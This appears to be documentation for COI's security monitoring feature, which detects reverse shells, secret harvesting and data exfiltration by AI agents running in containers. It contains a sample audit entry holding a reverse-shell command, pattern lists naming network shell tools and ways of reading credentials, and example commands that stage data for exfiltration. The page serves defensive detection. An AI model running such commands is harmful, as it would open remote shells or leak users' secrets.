# Security Monitoring

COI includes a built-in security monitoring system that actively watches AI tool behavior and responds to potential threats in real-time.

## Overview

The security monitoring daemon provides:

- **Real-time threat detection** for reverse shells, data exfiltration, and credential scanning
- **Automated response** based on threat severity (log → alert → pause → kill)
- **Persistent audit logging** in JSON Lines format
- **nftables-based network monitoring** for kernel-level packet visibility
- **Large file I/O detection** to catch data packaging/exfiltration attempts
- **Disk space monitoring** to prevent /tmp exhaustion

## Enabling Security Monitoring

Security monitoring has two independent subsystems. Enable each separately:

```toml
# ~/.coi/config.toml

# Process and filesystem monitoring (CPU-only, no kernel hooks required)
[monitoring]
enabled = true

# Network monitoring via nftables (requires nftables + systemd-journal access)
[monitoring.nft]
enabled = true
```

`[monitoring] enabled = true` activates process-level and filesystem-level threat detection — it watches spawned processes and file I/O rates. It requires no additional system privileges beyond what COI already has.

`[monitoring.nft] enabled = true` activates kernel-level network monitoring via nftables, which logs packet metadata to systemd-journal. This subsystem requires `nftables`, `libsystemd`, and the current user to be in the `systemd-journal` group (see Setup below). Run `coi health --verbose` to verify all prerequisites are met before enabling it.

You can enable either subsystem independently — process/filesystem monitoring without network monitoring, or vice versa.

## Threat Detection

The monitoring system detects multiple threat categories:

### Process-Level Threats

| Threat | Detection Method | Severity | Response |
|--------|-----------------|----------|----------|
| Reverse shells | Pattern matching on process commands (nc, bash -i, /dev/tcp) | CRITICAL | Kill |
| Environment scanning | Detecting reads of /proc/*/environ, credential files, language-specific env access patterns | WARNING | Alert |
| Large file reads | File read rate exceeds threshold (default 50MB) | HIGH | Pause |
| Large file writes | File write rate exceeds threshold (mirrors read threshold) | HIGH | Pause |
| Suspicious processes | Known attack tool patterns (socat, ncat, etc.) | HIGH | Alert/Pause |

### Filesystem Threats

| Threat | Detection Method | Severity | Response |
|--------|-----------------|----------|----------|
| Data exfiltration (read) | Reading >50MB of data (configurable) | HIGH | Pause |
| Data exfiltration (write) | Writing >50MB of data (tar, dd, etc.) | HIGH | Pause |
| /tmp exhaustion | /tmp usage exceeds 80% | WARNING | Alert |

### Network-Level Threats (nftables)

| Threat | Detection Method | Severity | Response |
|--------|-----------------|----------|----------|
| Private network access | Connections to RFC1918 addresses (10.x, 172.16.x, 192.168.x) | WARNING | Alert |
| Metadata endpoint | Access to 169.254.169.254 (cloud metadata service) | CRITICAL | Kill |
| Suspicious ports | Connections to common attack ports (4444, 5555, 31337) | HIGH | Alert |
| DNS anomalies | Unusual DNS query patterns | INFO | Log |

**Note:** The Incus bridge gateway IP is automatically excluded from RFC1918 private network checks. This prevents false-positive HIGH alerts on routine DNS/NTP traffic routed through the gateway, which could otherwise incorrectly pause or freeze the container.

## Threat Levels

| Level | Description | Default Action |
|-------|-------------|----------------|
| INFO | Normal activity, logged for audit | Log only |
| WARNING | Suspicious but not necessarily malicious | Alert user |
| HIGH | Likely malicious, requires attention | Pause container (if `auto_pause_on_high` enabled) |
| CRITICAL | Confirmed malicious activity | Kill container (if `auto_kill_on_critical` enabled) |

## Automated Response

The system responds based on threat severity:

1. **Log**: Record the event for later review
2. **Alert**: Display warning to user in real-time
3. **Pause**: Suspend the container (user can resume or kill)
4. **Kill**: Terminate the container immediately

### Unfreezing Paused Containers

When a container is paused due to a HIGH threat, you can investigate and unfreeze:

```bash
# List frozen containers
coi list

# Unfreeze a specific container
coi unfreeze <container-name>

# Unfreeze all frozen COI containers
coi unfreeze
```

**Note:** Only containers in the Frozen state can be unfrozen. Review the audit log before unfreezing to understand what triggered the pause.

## Configuration

Full configuration options for `~/.coi/config.toml`:

```toml
[monitoring]
enabled = true                    # Enable security monitoring
poll_interval_sec = 2             # How often to check (seconds)
auto_pause_on_high = true         # Pause container on HIGH threats
auto_kill_on_critical = true      # Kill container on CRITICAL threats

# File I/O thresholds
file_read_threshold_mb = 50       # Alert if >50MB read in one cycle
file_read_rate_mb_per_sec = 10    # Alert if reading >10MB/sec sustained

[monitoring.nft]
enabled = true                    # Enable nftables network monitoring
rate_limit_per_second = 100       # Normal traffic: 100 packets/second logged
dns_query_threshold = 100         # Alert if >N DNS queries/min
log_dns_queries = true            # Separate DNS logging
```

### Threat Deduplication

The monitoring system includes automatic threat deduplication with a 30-second window. This prevents alert spam when the same threat pattern is detected repeatedly (e.g., a script that continuously scans environment variables).

## Audit Logs

All security events are logged to `~/.coi/audit/<container-name>.jsonl`:

```json
{"timestamp":"2026-02-18T10:23:45Z","container":"coi-abc123-1","type":"process","threat":"reverse_shell","command":"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1","severity":"critical","action":"killed"}
{"timestamp":"2026-02-18T10:24:01Z","container":"coi-abc123-1","type":"filesystem","threat":"large_write","bytes":104857600,"severity":"high","action":"paused"}
{"timestamp":"2026-02-18T10:25:30Z","container":"coi-abc123-1","type":"network","threat":"private_network","dest":"192.168.1.100:22","severity":"warning","action":"logged"}
```

Network events from nftables are logged separately to `~/.coi/audit/<container-name>-nft.jsonl`.


### Audit Log Field Reference

Every JSONL event contains these common fields:

| Field | Type | Description |
|-------|------|-------------|
| `timestamp` | string | ISO 8601 UTC timestamp of the event |
| `container` | string | Container name (e.g., `coi-abc123-1`) |
| `type` | string | Event category: `process`, `filesystem`, or `network` |
| `threat` | string | Threat identifier (see tables above for values) |
| `severity` | string | `info`, `warning`, `high`, or `critical` |
| `action` | string | Response taken: `logged`, `alerted`, `paused`, or `killed` |

Type-specific fields:

| Field | Present when | Description |
|-------|-------------|-------------|
| `command` | `type = "process"` | Full command string of the suspicious process |
| `pid` | `type = "process"` | Process ID |
| `bytes` | `type = "filesystem"` | Bytes read or written that triggered the threshold |
| `path` | `type = "filesystem"` | File path involved (when available) |
| `dest` | `type = "network"` | Destination address and port (e.g., `192.168.1.100:22`) |
| `proto` | `type = "network"` | Protocol: `tcp` or `udp` |

NFT network events (written to `<container-name>-nft.jsonl`) additionally include:

| Field | Description |
|-------|-------------|
| `src` | Source IP:port inside the container |
| `rule` | The nftables rule that matched |
| `iif` | Inbound interface |
| `oif` | Outbound interface |

View audit logs:

```bash
# Real-time monitoring dashboard (auto-detects container from current workspace)
coi monitor

# Or specify a container explicitly
coi monitor coi-abc123-1

# Specify workspace path for auto-detection
coi monitor --workspace /path/to/project

# Review historical events
cat ~/.coi/audit/coi-abc123-1.jsonl

# Filter by severity
cat ~/.coi/audit/coi-abc123-1.jsonl | grep '"level":"high"'
cat ~/.coi/audit/coi-abc123-1.jsonl | grep '"level":"critical"'
```

## `coi audit` — Live Threat-Event Streaming

`coi audit` exposes the audit stream as JSON Lines on stdout, ready to pipe into a SIEM, `jq`, or a flat file.

### Basic Usage

```bash
# Dump the host-side audit log for the container in the current workspace
coi audit

# Dump the host-side audit log for a specific container
coi audit coi-abc123-1

# Stream live events from the running container (in-container collector)
coi audit coi-abc123-1 --follow

# Re-stream a saved recording from a custom path
coi audit --file ./session.jsonl
```

### Two Operating Modes

**Dump mode** (default, no `--follow`): reads `~/.coi/audit/<container>.jsonl` written by the security monitoring daemon and prints it to stdout. Use this to review historical events after a session ends.

**Follow mode** (`--follow`): pushes a small POSIX-sh collector into the running container via `incus exec` and streams live events as they happen. No daemon is installed — the collector exits when `coi audit` is interrupted. Requires the container to be running.

### Event Format

All events are JSON Lines (one object per line). The `type` field identifies the event source:

| `type` | Source | Key fields |
|--------|--------|------------|
| `exec` | `ps` diff every 2 s | `pid`, `ppid`, `comm`, `args` |
| `net` | `ss -tunp` diff every 5 s | `proto`, `state`, `local`, `peer`, `pid`, `comm` |
| `file` | auditd `PATH` records | `path`, `op`, `pid`, `comm` |
| `audit` | auditd / syslog / auth.log | `msg`, `raw` |
| `heartbeat` | Emitted every 10 s | `seq`, `sources` |

Every event also carries:

| Field | Description |
|-------|-------------|
| `ts` | ISO 8601 UTC timestamp with millisecond precision |
| `sessionId` | Container name (set by the host-side collector) |
| `container` | Container name |

Fields are sparse-populated with `omitempty` — only relevant fields appear for each event type.

**Example output:**

```jsonl
{"ts":"2026-05-05T14:30:11.123Z","sessionId":"coi-abc123-1","container":"coi-abc123-1","type":"exec","pid":1234,"ppid":1,"comm":"curl","args":"curl https://example.com"}
{"ts":"2026-05-05T14:30:12.005Z","sessionId":"coi-abc123-1","container":"coi-abc123-1","type":"net","proto":"tcp","state":"ESTAB","local":"10.47.62.5:54321","peer":"93.184.216.34:443","comm":"curl"}
{"ts":"2026-05-05T14:30:20.000Z","sessionId":"coi-abc123-1","container":"coi-abc123-1","type":"heartbeat","seq":1,"sources":"ss ps"}
```

### Event Sources (in priority order)

When `--follow` is active, the in-container collector tries sources in order:

1. **auditd** — tails `/var/log/audit/audit.log` if auditd is running; `PATH` records → `type=file`, `EXECVE`/`SYSCALL` records → `type=audit`
2. **syslog / auth.log** — fallback when auditd is absent; all lines become `type=audit` events
3. **`ss` snapshots** — `ss -tunp` every 5 s; only *new* connections (diff against previous snapshot) become `type=net` events
4. **`ps` snapshots** — `ps` every 2 s; only *new* PIDs (diff) become `type=exec` events
5. **heartbeat** — a `type=heartbeat` event every 10 s so the host can detect if the agent dies

The `sources` field of each heartbeat lists which sources are active (e.g. `"ss ps"` when auditd is absent).

### Heartbeat Liveness Detection

The host-side watcher monitors agent liveness:

- **Stale threshold**: 35 s (≈3 missed heartbeats + 5 s grace)
- When stale: a warning is printed to stderr **and** a synthetic `type=audit msg=agent.stale` event is injected into the stream so downstream consumers see it
- When recovered: an `msg=agent.alive` event is emitted

```
[audit] WARNING agent silent on coi-abc123-1 for 36s (last heartbeat 2026-05-05T12:34:46Z)
[audit] agent recovered on coi-abc123-1 after 36s of silence
```

### Filtering and Piping

```bash
# Show only network connections
coi audit coi-abc123-1 --follow | jq -c 'select(.type=="net")'

# Show only new processes
coi audit coi-abc123-1 --follow | jq -c 'select(.type=="exec")'

# Save a full session recording
coi audit coi-abc123-1 --follow > ~/recordings/session-$(date +%Y%m%d).jsonl

# Replay a saved recording
coi audit --file ~/recordings/session-20260505.jsonl | jq '.type' | sort | uniq -c

# Count events by type from a live session
coi audit coi-abc123-1 --follow | jq -r '.type' | sort | uniq -c
```

### Tuning the In-Container Agent

The collector intervals can be adjusted via environment variables before launching `coi audit`:

| Variable | Default | Effect |
|----------|---------|--------|
| `COI_AUDIT_NET_INTERVAL` | `5` | Seconds between `ss` snapshots |
| `COI_AUDIT_PROC_INTERVAL` | `2` | Seconds between `ps` snapshots |
| `COI_AUDIT_HEARTBEAT_INTERVAL` | `10` | Seconds between heartbeat events |

```bash
# Higher-resolution process tracking (1 s intervals)
COI_AUDIT_PROC_INTERVAL=1 coi audit coi-abc123-1 --follow
```

### Resource Overhead

The in-container collector has negligible overhead: ~4.5 MB RSS and ~0.0% CPU when idle. No eBPF, no daemon install, no new Go dependencies. The collector only runs while `coi audit --follow` is active and terminates immediately on Ctrl+C.

## nftables Network Monitoring

For complete network visibility, COI uses nftables kernel-level packet filtering:

### Setup

```bash
# Install dependencies
sudo apt install nftables libsystemd-dev

# Add user to systemd-journal group
sudo usermod -aG systemd-journal $USER

# Allow passwordless nft commands
echo "$USER ALL=(ALL) NOPASSWD: /usr/sbin/nft" | sudo tee /etc/sudoers.d/coi-nft

# Verify setup
coi health --verbose
```

Or use the provided setup script:

```bash
./scripts/install-nft-deps.sh
```

### How It Works

1. COI injects nftables rules that log packet metadata to systemd-journal
2. The monitoring daemon streams logs from journald in real-time
3. Suspicious patterns trigger alerts based on destination IPs and ports
4. All events are recorded to the audit log
5. Rules are automatically cleaned up when containers are killed or stopped

### Environment Scanning Detection

The environment scanning detector catches a wide range of techniques used to harvest secrets:

- **Shell commands:** `env`, `printenv`, `set`, `export`
- **Direct `/proc` access:** `grep`, `cat`, `strings`, `xxd`, `hexdump`, or `xargs` reading `/proc/*/environ`
- **Language-specific patterns:**
  - Python: `os.environ`, `os.getenv`
  - Node.js: `process.env`
  - Ruby: `ENV[]`
  - awk: `ENVIRON[]`
- **Text search for secrets:** `grep`, `sed`, or `awk` with keywords like `api`, `key`, `password`, `secret`, `token`, `credential`, `auth`

### Dropped Event Tracking

Under heavy network traffic, the event channel may fill up. The NFT monitor tracks dropped events atomically and reports via the `OnError` callback on the 1st drop and every 100th subsequent drop. The event channel buffer is sized at 1000 events to absorb traffic bursts.

### Orphan Rule Cleanup

If containers are killed without proper cleanup (e.g., force-kill, crash), nftables rules can accumulate. COI handles this automatically:

- `coi clean --orphans` detects and removes orphaned nftables rules and chains
- Chain existence is verified before rule operations to prevent errors
- Rules are cleaned up on all termination paths: normal exit, `coi shutdown`, `coi kill`, and security responder auto-kill

### Configuration

```toml
[monitoring.nft]
enabled = true                    # Enable nftables monitoring
rate_limit_per_second = 100       # Normal traffic: 100 packets/second logged
dns_query_threshold = 100         # Alert if >N DNS queries/min
log_dns_queries = true            # Separate DNS logging
```

## Health Checks

The `coi health` command verifies monitoring prerequisites:

```
MONITORING:
  [OK]   nftables           Available and configured
  [OK]   systemd journal    Access granted (systemd-journal group)
  [OK]   libsystemd         Development library installed
  [OK]   Monitoring config  Enabled with auto_pause=true
  [OK]   Audit log dir      ~/.coi/audit (writable)
  [OK]   Cgroup availability Cgroups v2 available
```

## Best Practices

1. **Always enable monitoring for untrusted projects** - Set `[monitoring] enabled = true` in config when working with unfamiliar codebases

2. **Review audit logs after sessions** - Check `~/.coi/audit/<container-name>.jsonl` for any suspicious activity

3. **Configure appropriate thresholds** - Adjust `file_read_threshold_mb` based on your project's normal behavior (large codebases may need higher thresholds)

4. **Use network isolation together** - Combine monitoring with [Network Isolation](Network-Isolation) for defense-in-depth

5. **Don't disable auto_pause without good reason** - It's your last line of defense against active threats

6. **Investigate before unfreezing** - When a container is paused, check `~/.coi/audit/<container-name>.jsonl` before using `coi unfreeze`

## Example: Detecting Data Exfiltration

The monitoring system can detect both read-based and write-based exfiltration attempts:

**Read-based exfiltration** (agent reads sensitive files):
```
# Agent tries to read all source files
find . -name "*.py" -exec cat {} \;
# → Triggers HIGH threat if total read exceeds threshold
```

**Write-based exfiltration** (agent packages data for transfer):
```
# Agent creates archive for exfiltration
tar -czf /tmp/data.tar.gz /workspace
# → Triggers HIGH threat when write exceeds threshold
```

Both patterns are detected and can automatically pause the container before the data leaves.

## Limitations

- **Process monitoring requires cgroups v2** - Most modern Linux distributions use cgroupsv2 by default
- **nftables monitoring requires root (via sudo)** - Passwordless sudo is configured for specific nft commands only
- **macOS/Colima** - nftables monitoring is not available; process monitoring works via limactl wrapper
- **Disk space monitoring** - Requires /tmp to be a separate filesystem (tmpfs) to detect usage percentage
- **NFT monitoring errors route through OnError callback** - Errors are written to `~/.coi/logs/<container>.stderr.log` to avoid corrupting the TUI; review them with `coi logs <container>`

## Troubleshooting

### "nftables not available"

```bash
sudo apt install nftables
sudo systemctl enable --now nftables
```

### "systemd-journal access denied"

```bash
sudo usermod -aG systemd-journal $USER
# Log out and back in
```

### "Monitoring config disabled"

Add to `~/.coi/config.toml`:

```toml
[monitoring]
enabled = true
```

See the configuration section above for how to enable monitoring.

### Container paused unexpectedly

1. Check the audit log:
   ```bash
   cat ~/.coi/audit/<name>.jsonl
   ```

2. Look for HIGH-level threats that triggered the pause

3. If it's a false positive (e.g., legitimate large file operation), you can:
   - Increase the threshold in config
   - Unfreeze the container: `coi unfreeze <name>`

### NFT rules not cleaned up

NFT monitoring rules are automatically cleaned up when containers are:
- Killed via `coi kill`
- Stopped via `coi shutdown`
- Auto-killed by the security responder

If rules persist after container deletion, run:
```bash
coi clean --orphans
```

---

## See Also

- [Session Logs](Session-Logs) - COI operational logs (`coi logs`)
- [Security Best Practices](Security-Best-Practices) - Recommended configuration for different threat levels
- [Network Isolation](Network-Isolation) - Network-layer threat filtering
- [Troubleshooting](Troubleshooting) - Diagnosing false positives and monitoring issues
- [Configuration](Configuration) - Enabling and tuning the monitoring system
